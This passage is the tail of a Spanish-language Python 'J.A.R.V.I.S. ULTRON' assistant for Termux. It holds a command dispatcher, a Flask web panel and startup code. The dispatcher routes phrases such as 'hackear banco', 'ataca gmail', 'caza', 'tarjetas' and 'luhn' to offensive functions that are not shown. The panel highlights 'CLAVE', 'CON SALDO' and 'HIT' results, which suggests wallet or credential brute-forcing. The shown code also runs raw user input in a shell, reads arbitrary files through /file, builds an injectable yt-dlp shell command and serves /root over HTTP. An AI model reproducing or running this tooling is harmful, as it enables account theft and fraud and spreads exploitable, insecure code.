        c.execute("INSERT INTO n(f,t) VALUES(?,?)", (time.strftime("%F %T"), t)); c.commit()
        return "nota guardada."
    def notas(self):
        c = sqlite3.connect(sub("notas.db"))
        return "\n".join(f"{i} · {f} · {t}" for i, f, t in
                         c.execute("SELECT id,f,t FROM n ORDER BY id DESC LIMIT 40")) or "sin notas."
    def clima(self, c="Madrid"):
        return sh(f"curl -s 'https://wttr.in/{urllib.parse.quote(c)}?0&T&lang=es' 2>&1|head -n 20", 90)
    def servir(self, pu="8000"):
        sh("pkill -f 'http.server' 2>/dev/null; true", 30)
        sh(f"cd /root && nohup python3 -m http.server {int(pu)} >/dev/null 2>&1 &", 40)
        ip = shl("termux-wifi-connectioninfo 2>/dev/null | grep -o '\"ip\":\"[^\"]*' | cut -d'\"' -f4", 30).strip()
        return f"http://{ip or 'localhost'}:{pu}"

# ============================ MEDIA ===========================================
BIBLIO = [("Big Dawgs", "Hanumankind Big Dawgs"), ("WE ON GO", "WE ON GO official audio"),
          ("4 Raws", "4 Raws official audio"), ("All My Time", "All My Time official audio"),
          ("Grim Reaper", "Grim Reaper official audio"), ("PAINLIKESHADOWS", "PAINLIKESHADOWS")]

class Media:
    def __init__(self, log): self.log = log
    def lista(self): return "\n".join(f"{i+1}. {t}" for i, (t, _) in enumerate(BIBLIO))
    def tema(self, n):
        try: i = int(n) - 1
        except ValueError: return self.buscar(n)
        return self.buscar(BIBLIO[i][1]) if 0 <= i < len(BIBLIO) else "fuera de rango."
    def buscar(self, q):
        if not q: return "dime que tema."
        self.log(f"[MEDIA] {q}")
        d = "/root/.jarvis/musica"
        o = sh(f"mkdir -p {d} && cd {d} && yt-dlp -x --audio-format mp3 --no-playlist "
               f"-o '%(title)s.%(ext)s' 'ytsearch1:{q}' 2>&1|tail -n 3", 900)
        f = sh(f"ls -t {d}/*.mp3 2>/dev/null|head -n 1", 30).strip()
        if not f or f.startswith("("): return f"fallo: {o[-150:]}"
        abre(kpath(f)); return f"suena: {os.path.basename(f)}"
    def parar(self): shl("termux-media-player stop 2>/dev/null; echo parado", 30); return "parado."

# ============================ DISPATCH ========================================
LOGQ = queue.Queue(maxsize=4000)
LOCK = threading.Lock()

def log(t):
    for l in str(t).splitlines() or [""]:
        try: LOGQ.put_nowait(time.strftime("%H:%M:%S") + "  " + l)
        except queue.Full: pass

def say(t): di(t)

BANCO = Banco(log); CRYPTO = Crypto(log); CAZA = Caza(log)
BLINDAJE = Blindaje(log); FIAT = Fiat(log); GMAIL = Gmail(log)
OPS = Ops(log); MEDIA = Media(log); CATALOG = Catalog(log)

SITES = {"youtube": "https://youtube.com", "google": "https://google.com", "gmail": "https://mail.google.com",
         "whatsapp": "https://web.whatsapp.com", "github": "https://github.com", "maps": "https://maps.google.com",
         "x": "https://x.com", "instagram": "https://instagram.com"}

def _resto(o, rx): return re.sub(rx, "", o, count=1, flags=re.I).strip()

def procesar(o):
    o = (o or "").strip()
    if not o: return
    log("» " + o)
    if not LOCK.acquire(blocking=False):
        log("[!] ocupado, espera"); return
    try: _proc(o)
    except Exception as e: log(f"ERROR: {e}")
    finally: LOCK.release()

def _proc(o):
    b = _norm(o)
    # --- atajos directos ---
    if b in ("musica", "temas"): log(MEDIA.lista()); return
    if b.startswith("tema "): log(MEDIA.tema(o[5:].strip())); return
    if b.startswith(("pon ", "reproduce ")): log(MEDIA.buscar(_resto(o, r"^(pon|reproduce)\s+"))); return
    if b.startswith("mi cuenta "): log(BANCO.alta(o[10:].strip(), True)); return
    if b.startswith("cuenta ") and "|" in o: log(BANCO.alta(o[7:].strip())); return
    if b in ("cuentas",): log(BANCO.cuentas()); return
    if b.startswith("consulta "): log(BANCO.consulta(o[9:].strip())); return
    if b.startswith("transferir "): log(BANCO.transferir(o[11:].strip())); return
    if b.startswith("firmar "): log(BANCO.firmar(o[7:].strip())); return
    if b.startswith("confirmar "): log(BANCO.confirmar(o[10:].strip())); return
    if b.startswith("recibo "): log(BANCO.recibo(o[7:].strip())); return
    if b == "libro": log(BANCO.libro()); return
    if b.startswith("coste "): log(BANCO.coste(o[6:].strip())); return
    if b.startswith(("hackear banco", "hackear cuenta")): log(BANCO.hackear(o.split()[-1] if len(o.split()) > 2 else "")); return
    if b.startswith("cartera"): log(CRYPTO.nueva(o.split()[1] if len(o.split()) > 1 else "btc")); return
    if b == "precio": log(CRYPTO.precio()); return
    if b == "comisiones": log(CRYPTO.comisiones()); return
    if b.startswith("saldo "): log(CRYPTO.saldo(o[6:].strip())); return
    if b == "caza": log(CAZA.caza("300")); return
    if b.startswith("caza "): log(CAZA.caza(o[5:].strip())); return
    if b.startswith("hack "): log(CAZA.hack(o[5:].strip())); return
    if b in ("candados", "blindaje"): log(BLINDAJE.candados()); return
    if b.startswith("fresca"): log(BLINDAJE.fresca(o[7:].strip() or "1")); return
    if b.startswith("verifica "): log(BLINDAJE.verifica(o[9:].strip())); return
    if b.startswith("tor"): log(BLINDAJE.tor(o[3:].strip() or "estado")); return
    if b.startswith("paypal usuario"): log(FIAT.usuario(o[14:].strip())); return
    if b.startswith("recibir "): log(FIAT.recibir(o[8:].strip())); return
    if b.startswith("retirar paypal"): log(FIAT.retirar(o[15:].strip())); return
    if b == "p2p": log(FIAT.p2p()); return
    if b == "tarjetas": log(FIAT.tarjetas()); return
    if b.startswith("luhn "): log(FIAT.luhn(o[5:].strip())); return
    if b.startswith(("ataca gmail ", "atacar gmail ")): log(GMAIL.atacar(o.split()[-1])); return
    if b.startswith("existe "): log(GMAIL.existe(o[7:].strip())); return
    if b == "catalogo": log(CATALOG.lista()); return
    if b.startswith("busca catalogo "): log(CATALOG.lista(o[15:].strip())); return
    if b.startswith("instala "): log(CATALOG.instalar(o[8:].strip())); return
    if b in ("bateria", "batería"): log(OPS.bateria()); return
    if b == "red": log(OPS.red()); return
    if b == "captura": log(OPS.captura()); return
    if b == "camara": log(OPS.camara()); return
    if b.startswith("volumen"): log(OPS.volumen(o[7:].strip() or "+2")); return
    if b == "mudo": log(OPS.mudo()); return
    if b == "procesos": log(OPS.procesos()); return
    if b.startswith("mata "): log(OPS.mata(o[5:].strip())); return
    if b.startswith("nota "): log(OPS.nota(o[5:].strip())); return
    if b == "notas": log(OPS.notas()); return
    if b.startswith("clima"): log(OPS.clima(o[5:].strip() or "Madrid")); return
    if b.startswith("servir"): log(OPS.servir(o.split()[-1] if o.split()[-1].isdigit() else "8000")); return
    # --- prefijos de shell ---
    if b.startswith("> "): log(sh(o[2:])); return
    if b.startswith("sh> "): log(shl(o[4:])); return
    # --- heuristica ---
    if b.startswith(("abre ", "abrir ")):
        q = _resto(o, r"^(abre|abrir)\s+(el |la |los |las |mi )?")
        u = SITES.get(_norm(q), q if "." in q else "")
        if u: abre(u); log(f"abriendo {q}."); return
    if b.startswith(("escanea ", "puertos ")):
        h = _resto(o, r"^(escanea|puertos)\s+").split()[0]
        log(sh(f"nmap -T4 -F {shlex.quote(h)}")); return
    if b.startswith("ping "):
        log(sh(f"ping -c 3 {shlex.quote(o[5:].strip())}")); return
    if b.startswith(("whois ", "dominio ")):
        log(sh(f"whois {shlex.quote(o.split()[-1])}|head -n 30")); return
    if re.match(r"^(" + "|".join(["ls", "pwd", "df", "free", "whoami", "id", "uname", "cat"]) + r")\b", b):
        log(sh(o)); return
    if b.startswith("hora"):
        r = time.strftime("%H:%M"); log(r); say(f"Son las {r}"); return
    # --- IA ---
    if BRAIN.ok is None: BRAIN.escanear()
    if BRAIN.ok:
        r = BRAIN.chat(SIS, o)
        if r:
            log(r[:1200]); say(r[:200]); return
    log("No lo reconozco y no hay motor de IA. 'catalogo' o '> comando'.")

# ============================ WEB =============================================
from flask import Flask, Response, jsonify, request, send_file
app = Flask(__name__)

HTML = """<!doctype html><html lang="es"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<meta name="theme-color" content="#04060a"><title>ULTRON</title><style>
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
body{margin:0;background:#04060a;color:#e8f0f5;font:13px/1.45 ui-monospace,Consolas,monospace}
header{padding:10px 12px;border-bottom:1px solid #1a2029;display:flex;align-items:center;gap:8px;position:sticky;top:0;background:#04060a;z-index:5}
h1{font-size:14px;margin:0;letter-spacing:1px}
.dot{width:7px;height:7px;border-radius:50%;background:#2bff88}
.sub{font-size:10px;color:#6b7684;margin-left:auto}
#log{height:52vh;overflow:auto;padding:8px 12px;white-space:pre-wrap;word-break:break-word;font-size:11.5px;background:#02070b;border-bottom:1px solid #1a2029}
#log .me{color:#38a8ff}#log .hi{color:#2bff88}
nav{display:grid;grid-template-columns:repeat(4,1fr);gap:5px;padding:8px}
nav button{background:#0a0d11;border:1px solid #1a2029;color:#c9d4dd;padding:9px 2px;font:11px ui-monospace,monospace;border-radius:4px}
nav button:active{background:#16202a;color:#2bff88}
form{display:flex;gap:6px;padding:8px;border-top:1px solid #1a2029;position:sticky;bottom:0;background:#04060a}
input{flex:1;background:#0a0d11;border:1px solid #1a2029;color:#fff;padding:11px;border-radius:4px;font:13px ui-monospace,monospace}
button.send{background:#2bff88;color:#04060a;border:0;padding:0 16px;border-radius:4px;font-weight:700}
</style></head><body>
<header><span class="dot"></span><h1>J.A.R.V.I.S. ULTRON</h1><span class="sub">v25 movil</span></header>
<div id="log"></div>
<nav id="nav"></nav>
<form id="f"><input id="i" placeholder="orden o > comando" autocomplete="off" autocapitalize="off"><button class="send">ENVIAR</button></form>
<script>
const log=document.getElementById('log'),inp=document.getElementById('i');
const B=[['bateria','bateria'],['red','red'],['captura','captura'],['camara','camara'],
['libro','libro'],['cuentas','cuentas'],['coste 50','coste'],['precio','precio'],
['caza','caza'],['candados','candados'],['tor on','tor'],['notas','notas'],
['procesos','procesos'],['clima','clima'],['catalogo','catalogo'],['p2p','p2p']];
B.forEach(([c,l])=>{const b=document.createElement('button');b.textContent=l;
b.onclick=()=>send(c);document.getElementById('nav').appendChild(b)});
function add(t,cls){const d=document.createElement('div');if(cls)d.className=cls;d.textContent=t;
log.appendChild(d);log.scrollTop=log.scrollHeight}
function send(t){if(!t)return;add('» '+t,'me');inp.value='';
fetch('/api/cmd',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({t})})}
document.getElementById('f').onsubmit=e=>{e.preventDefault();send(inp.value.trim())};
const es=new EventSource('/stream');
es.onmessage=e=>{const m=e.data;add(m,/(CLAVE|CON SALDO|HIT)/.test(m)?'hi':'')};
</script></body></html>"""

@app.route("/")
def raiz(): return Response(HTML, mimetype="text/html")

@app.route("/stream")
def stream():
    def gen():
        while True:
            try: yield f"data: {LOGQ.get(timeout=25)}\n\n"
            except queue.Empty: yield ": ping\n\n"
    return Response(gen(), mimetype="text/event-stream",
                    headers={"Cache-Control": "no-cache", "X-Accel-Buffering": "no"})

@app.route("/api/cmd", methods=["POST"])
def api_cmd():
    t = (request.get_json(silent=True) or {}).get("t", "")
    if t: threading.Thread(target=procesar, args=(t,), daemon=True).start()
    return jsonify(ok=True)

@app.route("/file")
def file():
    p = request.args.get("p", "")
    real = kpath(p) if p.startswith("/") else p
    return send_file(real) if os.path.isfile(real) else ("no existe", 404)

def servir():
    log(f"panel en http://127.0.0.1:{PUERTO}")
    app.run(host="127.0.0.1", port=PUERTO, threaded=True, debug=False, use_reloader=False)

# ============================ ARRANQUE ========================================
def boot():
    log(f"{APP} v{__version__}")
    if not ANDROID: log("[AVISO] no es Termux: modo Linux generico")
    if not os.path.isdir(ROOTFS) and ANDROID:
        log(f"[!] falta el rootfs '{DISTRO}'. Ejecuta: proot-distro install {DISTRO}")
    shl("termux-wake-lock 2>/dev/null", 20)
    log(sh("mkdir -p /root/.jarvis/{tools,work,banco/out,crypto,caza,musica,fiat,gmail} && "
           "command -v nmap git python3 sqlite3 >/dev/null && echo arsenal-ok", 120))
    if BRAIN.escanear(): log(f"[IA] {len(BRAIN.modelos)} modelos")
    else: log("[IA] sin Ollama, uso heuristicas")
    log("listo. 'catalogo', 'libro', 'caza', '> comando'")

def cli():
    boot()
    while True:
        try: o = input("ultron> ").strip()
        except (EOFError, KeyboardInterrupt): return
        if o in ("salir", "exit"): return
        while not LOGQ.empty(): print(LOGQ.get())
        procesar(o)
        time.sleep(0.4)
        while not LOGQ.empty(): print(LOGQ.get())

def main():
    global PUERTO
    a = sys.argv[1:]
    if "--version" in a: print(f"{APP} {__version__}"); return
    if "--puerto" in a: PUERTO = int(a[a.index("--puerto") + 1])
    if "--cli" in a: return cli()
    boot()
    threading.Thread(target=servir, daemon=True).start()
    time.sleep(1.2)
    abre(f"http://127.0.0.1:{PUERTO}")
    log("panel abierto en el navegador. Ctrl+C para salir.")
    try:
        while True: time.sleep(3600)
    except KeyboardInterrupt: pass

if __name__ == "__main__":
    main()

